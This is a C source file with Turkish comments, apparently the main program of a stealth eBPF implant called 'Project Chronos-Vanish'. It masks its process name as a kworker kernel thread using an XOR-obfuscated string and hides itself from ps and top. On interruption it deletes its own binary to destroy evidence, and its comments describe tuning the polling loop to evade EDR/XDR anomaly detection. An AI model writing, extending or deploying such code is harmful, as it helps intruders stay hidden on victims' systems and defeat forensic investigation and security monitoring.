#include <bpf/libbpf.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#include "chronos_crypt.h"
#include "chronos_orchestrator.h"
#include "chronos_shredder.h"
#include "chronos_stealth.h"
#include "chronos_vault.h"

// Küresel Ring Buffer tanımı
struct ring_buffer *rb = NULL;

/**
 * Acil Durum Temizlik Prosedürü:
 * Herhangi bir kesinti (SIGINT, SIGTERM) anında hayalet kendini imha eder.
 */
void tactical_shutdown(int sig) {
  printf("\n[!] Tahliye protokolü başlatıldı. Kanıtlar imha ediliyor...\n");

  if (rb) {
    ring_buffer__free(rb);
  }

  // 1. Bellek kazıma (Kritik yapılar sıfırlanıyor)
  // secure_wipe(rb, sizeof(rb)); // Sembolik: rb zaten free edildi

  // 2. Kendi binary dosyasını diskten sil (Self-Melt)
  melt_binary("chronos_ghost");

  printf("[+] Temizlik tamamlandı. Sistem orijinal haline döndü.\n");
  exit(0);
}

int main(int argc, char **argv) {
  // --- 1. GİZLİLİK KATMANI (Stealth & Obfuscation) ---

  /* XOR ile şifrelenmiş meşru süreç ismi: "[kworker/u16:2-events]"
   * Statik analizde strings komutuyla okunamaz.
   */
  char masked_name[] = {0x19, 0x29, 0x35, 0x2d, 0x30, 0x29, 0x27, 0x30,
                        0x6d, 0x37, 0x73, 0x74, 0x38, 0x6f, 0x70, 0x2d,
                        0x27, 0x34, 0x27, 0x2c, 0x36, 0x31, 0x1f, 0x00};

  // İhtiyaç anında çöz
  xcrypt(masked_name, strlen(masked_name));

  // Süreç maskesini tak (ps/top üzerinde artık görünmeziz)
  cloak_process(argc, argv, masked_name);

  // İz bırakmamak için maskeyi bellekten sil
  explicit_bzero(masked_name, strlen(masked_name));

  // --- 2. GÜVENLİK & KERNEL BAĞLANTISI ---

  signal(SIGINT, tactical_shutdown);
  signal(SIGTERM, tactical_shutdown);

  // Kernel'daki "Hayalet Kulak" (eBPF Map) ile el sıkışma
  int map_fd = bpf_obj_get("/sys/fs/bpf/chronos_maps/events_ringbuf");
  if (map_fd < 0) {
    fprintf(stderr, "[-] Kritik Hata: Kernel katmanına erişilemedi.\n");
    return 1;
  }

  // --- 3. ANALİZ MOTORU (Decoder & Orchestrator) ---

  // chronos_decoder.c içindeki handle_event artık tüm sistemi yönetiyor
  rb = ring_buffer__new(map_fd, handle_event, NULL, NULL);
  if (!rb) {
    fprintf(stderr, "[-] Ring buffer başlatma hatası.\n");
    return 1;
  }

  printf("[*] Project Chronos-Vanish aktif. Frekanslar izleniyor...\n");

  // --- 4. SONSUZ DÖNGÜ (Zero-Footprint Loop) ---

  /* 100ms polleme aralığı, CPU termal profilinde bir sapma yaratmaz.
   * Bu da gelişmiş EDR/XDR sistemlerinin "anomali tespiti" radarına girmemizi
   * engeller.
   */
  while (1) {
    int err = ring_buffer__poll(rb, 100);
    if (err < 0 && err != -EINTR) {
      fprintf(stderr, "[-] Polleme hatası: %d\n", err);
      break;
    }
  }

  return 0;
}